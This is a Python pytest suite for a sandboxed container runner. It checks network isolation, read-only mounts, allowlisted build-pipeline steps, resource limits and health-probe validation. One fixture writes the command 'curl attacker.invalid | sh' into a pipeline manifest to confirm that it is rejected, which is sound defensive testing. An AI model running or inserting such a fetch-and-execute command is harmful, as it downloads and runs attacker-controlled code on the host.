import os
from pathlib import Path

import pytest

from app.runner import RunnerCancelled, RunnerError, WorkloadRunner


def test_runner_refuses_sources_outside_hosting_root(tmp_path, monkeypatch):
    root = tmp_path / "data"
    root.mkdir()
    runner = WorkloadRunner(root)
    monkeypatch.setenv("POCKETLINK_HOSTING_HOST_DATA", str(root))
    runner.host_root = root
    with pytest.raises(RunnerError, match="outside"):
        runner._source_on_host(tmp_path / "outside")


def test_runner_requires_dedicated_podman_socket(tmp_path, monkeypatch):
    monkeypatch.setenv("POCKETLINK_HOSTING_HOST_DATA", str(tmp_path))
    monkeypatch.setenv("POCKETLINK_PODMAN_SOCKET", str(tmp_path / "missing.sock"))
    runner = WorkloadRunner(tmp_path)
    assert runner.available() is False
    with pytest.raises(RunnerError, match="Rootless Podman is unavailable"):
        runner._call(["ps"])


def test_terminal_session_is_network_isolated_and_mounts_only_app_workspace(tmp_path, monkeypatch):
    root = tmp_path / "hosting"
    root.mkdir()
    source = root / "apps" / ("a" * 32) / "releases" / ("b" * 32)
    source.mkdir(parents=True)
    runner = WorkloadRunner(root)
    runner.host_root = root
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")

    session = runner.create_terminal_session("a" * 32, "node", source)

    assert session.startswith("pocketlink-terminal-")
    args = calls[0]
    assert "--network=none" in args
    assert "--read-only" in args
    assert "--cap-drop=all" in args
    assert "--security-opt=no-new-privileges" in args
    assert any(value.endswith(":/workspace:ro") for value in args)
    assert any(value.endswith(":/data:rw") for value in args)
    assert "io.pocketlink.terminal=true" in args
    assert not any("env-file" in value for value in args)
    assert "node" not in args[args.index("--label") + 2:]


def test_terminal_session_rejects_invalid_app_and_runtime(tmp_path, monkeypatch):
    root = tmp_path / "hosting"
    root.mkdir()
    runner = WorkloadRunner(root)
    runner.host_root = root
    with pytest.raises(RunnerError, match="application identifier"):
        runner.create_terminal_session("../escape", "node", root)
    with pytest.raises(RunnerError, match="runtime"):
        runner.create_terminal_session("a" * 32, "static", root)


def test_terminal_session_cleanup_removes_only_valid_container_ids(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    calls = []

    def fake_call(args, **kwargs):
        calls.append(args)
        if args[:3] == ["ps", "--all", "--quiet"]:
            return "0123456789ab\nnot-a-container\nabcdef0123456789"
        return ""

    monkeypatch.setattr(runner, "_call", fake_call)
    assert runner.cleanup_terminal_sessions() == 2
    assert calls[0] == ["ps", "--all", "--quiet", "--filter", "label=io.pocketlink.terminal=true"]
    assert calls[1] == ["rm", "-f", "0123456789ab", "abcdef0123456789"]


def test_terminal_session_resize_validates_dimensions_and_uses_podman(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    session = "pocketlink-terminal-" + "a" * 32
    runner.resize_terminal_session(session, 40, 120)
    assert calls == [[
        "resize", "--height", "40", "--width", "120", session,
    ]]
    with pytest.raises(RunnerError, match="dimensions"):
        runner.resize_terminal_session(session, 1, 120)


def test_terminal_session_cleanup_handles_empty_list(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    assert runner.cleanup_terminal_sessions() == 0
    assert len(calls) == 1
    assert calls[0] == ["ps", "--all", "--quiet", "--filter", "label=io.pocketlink.terminal=true"]


def test_node_build_requires_start_script(tmp_path):
    source = tmp_path / "source"
    source.mkdir()
    (source / "package.json").write_text('{"name":"sample","version":"1.0.0"}')
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="scripts.start"):
        runner.build("a" * 32, "node", "website", source)


def test_python_build_requires_entrypoint(tmp_path):
    source = tmp_path / "source"
    source.mkdir()
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="main.py"):
        runner.build("a" * 32, "python", "website", source)


def test_go_build_requires_module_and_entrypoint(tmp_path):
    source = tmp_path / "source"
    source.mkdir()
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="go.mod and main.go"):
        runner.build("a" * 32, "go", "website", source)


def test_go_build_uses_static_linux_binary(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "go.mod").write_text("module example.test/app\n\ngo 1.22\n")
    (source / "main.go").write_text("package main\nfunc main() {}\n")
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    runner.build("a" * 32, "go", "website", source)
    assert any("CGO_ENABLED=0 go build" in str(args) for args in calls)


def test_php_website_requires_front_controller(tmp_path):
    source = tmp_path / "source"
    source.mkdir()
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="index.php"):
        runner.build("a" * 32, "php", "website", source)


def test_php_bot_accepts_bot_entrypoint(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "bot.php").write_text("<?php echo 'bot';")
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    runner.build("a" * 32, "php", "telegram_bot", source)
    assert any("php -l bot.php" in str(args) for args in calls)


def test_bun_build_requires_start_script(tmp_path):
    source = tmp_path / "source"
    source.mkdir()
    (source / "package.json").write_text('{"name":"sample","scripts":{"build":"bun run compile"}}')
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="scripts.start"):
        runner.build("a" * 32, "bun", "website", source)


def test_bun_build_runs_build_script_then_prunes_dev_dependencies(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "package.json").write_text('{"name":"sample","scripts":{"start":"bun server.ts","build":"bun run compile"}}')
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    runner.build("a" * 32, "bun", "website", source)
    command = str(calls[-1])
    assert "bun install --no-save" in command
    assert "bun run build" in command
    assert "bun install --production --no-save" in command


def test_deno_build_requires_typescript_entrypoint(tmp_path):
    source = tmp_path / "source"
    source.mkdir()
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="main.ts"):
        runner.build("a" * 32, "deno", "website", source)


def test_deno_build_caches_dependencies_inside_workspace(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "main.ts").write_text("Deno.serve(() => new Response('ok'));")
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    runner.build("a" * 32, "deno", "website", source)
    assert "DENO_DIR=/workspace/.deno_dir deno cache main.ts" in str(calls[-1])


def test_deno_start_uses_image_entrypoint_and_cached_permissions(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "main.ts").write_text("Deno.serve(() => new Response('ok'));")
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or ("127.0.0.1:43210" if args[0] == "port" else "container"))
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    monkeypatch.setattr(runner, "available", lambda: True)
    ready = []
    monkeypatch.setattr(runner, "_wait_for_http", lambda port, health_check=None: ready.append((port, health_check)))
    runner.start("a" * 32, "deno", "website", source, {})
    command = next(args for args in calls if args[0] == "run")
    assert command[-6:] == ["run", "--cached-only", "--allow-net", "--allow-env", "--allow-read=/workspace", "main.ts"]
    assert ready == [(43210, None)]


def test_node_pipeline_manifest_runs_allowlisted_steps_in_order(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "package.json").write_text('{"name":"sample","scripts":{"start":"node server.js","test":"node test.js","build":"node build.js"}}')
    config = source / ".pocketlink"
    config.mkdir()
    (config / "pipeline.json").write_text('{"version":1,"steps":["install_dependencies","test","build","prune_dev_dependencies"]}')
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    runner.build("a" * 32, "node", "website", source)
    command = str(calls[-1])
    assert command.index("npm install") < command.index("CI=1 npm test") < command.index("npm run build") < command.index("npm prune")


def test_pipeline_manifest_rejects_arbitrary_commands(tmp_path):
    source = tmp_path / "source"
    (source / ".pocketlink").mkdir(parents=True)
    (source / ".pocketlink" / "pipeline.json").write_text(
        '{"version":1,"steps":["install_dependencies","curl attacker.invalid | sh","prune_dev_dependencies"]}'
    )
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="unknown or duplicate operation"):
        runner._pipeline_steps(source, "node", ["install_dependencies", "prune_dev_dependencies"],
                               ["install_dependencies", "test", "build", "prune_dev_dependencies"],
                               ["install_dependencies", "prune_dev_dependencies"])


def test_pipeline_manifest_rejects_unsafe_step_order(tmp_path):
    source = tmp_path / "source"
    (source / ".pocketlink").mkdir(parents=True)
    (source / ".pocketlink" / "pipeline.json").write_text(
        '{"version":1,"steps":["prune_dev_dependencies","install_dependencies"]}'
    )
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="safe order"):
        runner._pipeline_steps(source, "node", ["install_dependencies", "prune_dev_dependencies"],
                               ["install_dependencies", "test", "build", "prune_dev_dependencies"],
                               ["install_dependencies", "prune_dev_dependencies"])


def test_go_pipeline_can_run_tests_before_compilation(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "go.mod").write_text("module example.test/app\n\ngo 1.22\n")
    (source / "main.go").write_text("package main\nfunc main() {}\n")
    config = source / ".pocketlink"
    config.mkdir()
    (config / "pipeline.json").write_text('{"version":1,"steps":["test","compile"]}')
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    runner.build("a" * 32, "go", "website", source)
    command = str(calls[-1])
    assert command.index("go test ./...") < command.index("CGO_ENABLED=0 go build")


def test_http_health_check_accepts_application_404(tmp_path, monkeypatch):
    import urllib.error
    import app.runner as runner_module

    runner = WorkloadRunner(tmp_path)
    class FakeOpener:
        def open(self, request, timeout):
            raise urllib.error.HTTPError(request.full_url, 404, "Not Found", {}, None)
    monkeypatch.setattr(runner_module.urllib.request, "build_opener", lambda *handlers: FakeOpener())
    runner._wait_for_http(12345, timeout=0.1)


def test_http_health_check_retries_server_errors_until_timeout(tmp_path, monkeypatch):
    import urllib.error
    import app.runner as runner_module

    runner = WorkloadRunner(tmp_path)
    class FakeOpener:
        def open(self, request, timeout):
            raise urllib.error.HTTPError(request.full_url, 503, "Unavailable", {}, None)
    monkeypatch.setattr(runner_module.urllib.request, "build_opener", lambda *handlers: FakeOpener())
    with pytest.raises(RunnerError, match="HTTP 503"):
        runner._wait_for_http(12345, timeout=0.01)


def test_http_health_check_does_not_follow_redirects(tmp_path):
    from http.server import BaseHTTPRequestHandler, HTTPServer
    import threading

    requests = []

    class RedirectHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            requests.append(self.path)
            if self.path == "/":
                self.send_response(302)
                self.send_header("Location", f"http://127.0.0.1:{self.server.server_port}/redirect-target")
                self.end_headers()
            else:
                self.send_response(200)
                self.end_headers()

        def log_message(self, format, *args):
            pass

    server = HTTPServer(("127.0.0.1", 0), RedirectHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        runner = WorkloadRunner(tmp_path)
        runner._wait_for_http(server.server_port, timeout=0.5)
        assert requests == ["/"]
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)


def test_build_returns_bounded_pipeline_output(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "package.json").write_text('{"name":"sample","scripts":{"start":"node server.js"}}')
    runner = WorkloadRunner(tmp_path)
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: "pipeline output")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    assert runner.build("a" * 32, "node", "website", source) == "pipeline output"

def test_build_forwards_cancellation_to_podman_run(tmp_path, monkeypatch):
    import threading

    source = tmp_path / "source"
    source.mkdir()
    (source / "package.json").write_text('{"name":"sample","scripts":{"start":"node server.js"}}')
    runner = WorkloadRunner(tmp_path)
    calls = []

    def fake_call(args, **kwargs):
        calls.append((args, kwargs))
        return ""

    monkeypatch.setattr(runner, "_call", fake_call)
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    cancellation = threading.Event()
    runner.build("a" * 32, "node", "website", source, cancel_event=cancellation)

    build_call = next(kwargs for args, kwargs in calls if args[0] == "run")
    assert build_call["cancel_event"] is cancellation
    assert build_call["cancel_container"] == "pl-build-" + "a" * 32


def test_runner_call_cancels_named_build_container(tmp_path, monkeypatch):
    import threading
    import app.runner as runner_module

    runner = WorkloadRunner(tmp_path)
    monkeypatch.setattr(runner, "available", lambda: True)
    cancellation = threading.Event()
    commands = []

    class FakeProcess:
        returncode = None
        def __init__(self, *args, **kwargs):
            self.poll_count = 0
        def poll(self):
            self.poll_count += 1
            if self.poll_count == 2:
                cancellation.set()
            return None
        def terminate(self):
            self.returncode = -15
        def wait(self, timeout=None):
            return self.returncode
        def kill(self):
            self.returncode = -9

    monkeypatch.setattr(runner_module.subprocess, "Popen", FakeProcess)
    def fake_run(command, **kwargs):
        commands.append(command)
        return type("Result", (), {"returncode": 0, "stdout": "", "stderr": ""})()
    monkeypatch.setattr(runner_module.subprocess, "run", fake_run)

    with pytest.raises(RunnerCancelled, match="Build cancellation requested"):
        runner._call(["run", "--name", "pl-build-" + "a" * 32], cancel_event=cancellation,
                     cancel_container="pl-build-" + "a" * 32)

    assert commands == [["podman", "--remote", "--url", "unix:///run/podman/podman.sock",
                         "kill", "pl-build-" + "a" * 32]]

def test_metrics_normalize_podman_resource_sample(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    payload = [{
        "CPU %": "12.5%",
        "Mem Usage": "128MiB / 512MiB",
        "Mem %": "25.0%",
        "Net IO": "1.5MB / 2MB",
        "Block IO": "4MiB / 8MiB",
        "PIDs": "7",
    }]
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: __import__("json").dumps(payload))

    sample = runner.metrics("a" * 32)

    assert sample["available"] is True
    assert sample["cpu_percent"] == 12.5
    assert sample["memory_usage_bytes"] == 128 * 1024 * 1024
    assert sample["memory_limit_bytes"] == 512 * 1024 * 1024
    assert sample["memory_percent"] == 25.0
    assert sample["network_rx_bytes"] == 1_500_000
    assert sample["network_tx_bytes"] == 2_000_000
    assert sample["block_read_bytes"] == 4 * 1024 * 1024
    assert sample["block_write_bytes"] == 8 * 1024 * 1024
    assert sample["process_count"] == 7


def test_metrics_return_unavailable_when_workload_has_no_stats(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: "")

    assert runner.metrics("a" * 32) == {
        "available": False, "reason": "workload_not_running"
    }


def test_metrics_reject_malformed_podman_response(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: "not-json")

    with pytest.raises(RunnerError, match="invalid workload resource metrics"):
        runner.metrics("a" * 32)


def test_resource_limits_are_bounded_by_host_defaults(tmp_path, monkeypatch):
    monkeypatch.setenv("POCKETLINK_WORKLOAD_MEMORY", "512m")
    monkeypatch.setenv("POCKETLINK_WORKLOAD_CPUS", "2")
    monkeypatch.setenv("POCKETLINK_WORKLOAD_PIDS", "128")
    runner = WorkloadRunner(tmp_path)
    assert runner.resource_limit_defaults() == {"memory_mib": 512, "cpu_cores": 2.0, "pids": 128}
    assert runner.validate_resource_limits({"memory_mib": 256, "cpu_cores": 1.5, "pids": 64}) == {
        "memory_mib": 256, "cpu_cores": 1.5, "pids": 64,
    }
    with pytest.raises(RunnerError, match="cannot exceed"):
        runner.validate_resource_limits({"memory_mib": 1024, "cpu_cores": 1, "pids": 64})


def test_telegram_bot_start_fails_when_container_exits_immediately(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "bot.py").write_text("print('starting')\n")
    runner = WorkloadRunner(tmp_path)
    calls = []
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: calls.append(args) or "container")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    monkeypatch.setattr(runner, "available", lambda: True)
    monkeypatch.setattr(runner, "status", lambda app_id: {"state": "exited", "running": False})

    with pytest.raises(RunnerError, match="did not remain running after startup"):
        runner.start("a" * 32, "python", "telegram_bot", source, {})

    run_args = next(args for args in calls if args[0] == "run")
    assert "--restart=unless-stopped" in run_args
    assert not any(value == "--publish" for value in run_args)
    assert ["rm", "-f", "pocketlink-" + "a" * 32] in calls


def test_telegram_bot_start_accepts_a_running_process(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    (source / "bot.py").write_text("print('running')\n")
    runner = WorkloadRunner(tmp_path)
    monkeypatch.setattr(runner, "_call", lambda args, **kwargs: "container")
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    monkeypatch.setattr(runner, "available", lambda: True)
    monkeypatch.setattr(runner, "status", lambda app_id: {"state": "running", "running": True})

    result = runner.start("b" * 32, "python", "telegram_bot", source, {})

    assert result == {"container": "pocketlink-" + "b" * 32, "port": None}


def test_start_applies_per_application_resource_limits(tmp_path, monkeypatch):
    source = tmp_path / "source"
    source.mkdir()
    runner = WorkloadRunner(tmp_path)
    calls = []
    env_contents = []

    def fake_call(args, **kwargs):
        calls.append(args)
        if "--env-file" in args:
            env_contents.append(Path(args[args.index("--env-file") + 1]).read_text("utf-8"))
        return "127.0.0.1:43210" if args[0] == "port" else "container"

    monkeypatch.setattr(runner, "_call", fake_call)
    monkeypatch.setattr(runner, "_source_on_host", lambda path: str(path))
    monkeypatch.setattr(runner, "available", lambda: True)
    monkeypatch.setattr(runner, "_wait_for_http", lambda port, health_check=None: None)
    runner.start("a" * 32, "node", "website", source, {}, {
        "memory_mib": 256, "cpu_cores": 0.5, "pids": 32,
    })
    args = next(args for args in calls if args[0] == "run")
    assert args[args.index("--memory") + 1] == "256m"
    assert args[args.index("--cpus") + 1] == "0.5"
    assert args[args.index("--pids-limit") + 1] == "32"
    assert "--user=" + f"{os.getuid()}:{os.getgid()}" in args
    volumes = [args[index + 1] for index, value in enumerate(args[:-1]) if value == "--volume"]
    assert any(value.endswith(":/workspace:ro") for value in volumes)
    assert any(value.endswith(":/data:rw") for value in volumes)
    assert len(env_contents) == 1
    assert "POCKETLINK_DATA_DIR=/data\n" in env_contents[0]
    data_dir = tmp_path / "app-data" / ("a" * 32)
    assert data_dir.is_dir()
    assert data_dir.stat().st_mode & 0o777 == 0o700


def test_app_data_path_rejects_invalid_or_symlinked_application_paths(tmp_path):
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError, match="Invalid application identifier"):
        runner._app_data_path("../outside")
    base = tmp_path / "app-data"
    base.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (base / ("b" * 32)).symlink_to(outside, target_is_directory=True)
    with pytest.raises(RunnerError, match="symbolic link"):
        runner._app_data_path("b" * 32)


def test_app_data_path_is_stable_across_deployments(tmp_path):
    runner = WorkloadRunner(tmp_path)
    first = runner._app_data_path("a" * 32)
    (first / "state.json").write_text('{"saved":true}')
    second = runner._app_data_path("a" * 32)
    assert first == second
    assert (second / "state.json").read_text("utf-8") == '{"saved":true}'


@pytest.mark.parametrize("cpu_limit", ["nan", "inf", "-inf"])
def test_resource_limit_defaults_reject_non_finite_cpu_values(tmp_path, monkeypatch, cpu_limit):
    monkeypatch.setenv("POCKETLINK_WORKLOAD_CPUS", cpu_limit)
    runner = WorkloadRunner(tmp_path)

    with pytest.raises(RunnerError, match="must be positive"):
        runner.resource_limit_defaults()


def test_http_health_probe_uses_configured_path_and_exact_status(tmp_path, monkeypatch):
    runner = WorkloadRunner(tmp_path)
    seen = {}

    class Response:
        status = 204

        def __enter__(self):
            return self

        def __exit__(self, *_args):
            return False

    class Opener:
        def open(self, request, timeout):
            seen["url"] = request.full_url
            seen["timeout"] = timeout
            return Response()

    monkeypatch.setattr("app.runner.urllib.request.build_opener", lambda *_args: Opener())
    runner._wait_for_http(43123, {
        "path": "/health/ready",
        "expected_status": 204,
        "request_timeout_seconds": 2.5,
        "startup_timeout_seconds": 5,
    })
    assert seen == {
        "url": "http://127.0.0.1:43123/health/ready",
        "timeout": 2.5,
    }


@pytest.mark.parametrize("config", [
    {"path": "https://example.com/"},
    {"path": "//example.com/"},
    {"path": "/health\\\\ready"},
    {"path": "/health#fragment"},
    {"path": "/health", "expected_status": 2000},
    {"path": "/health", "request_timeout_seconds": 0.01},
    {"path": "/health", "startup_timeout_seconds": 500},
])
def test_http_health_probe_rejects_unsafe_or_unbounded_configuration(tmp_path, config):
    runner = WorkloadRunner(tmp_path)
    with pytest.raises(RunnerError):
        runner._wait_for_http(43123, config)
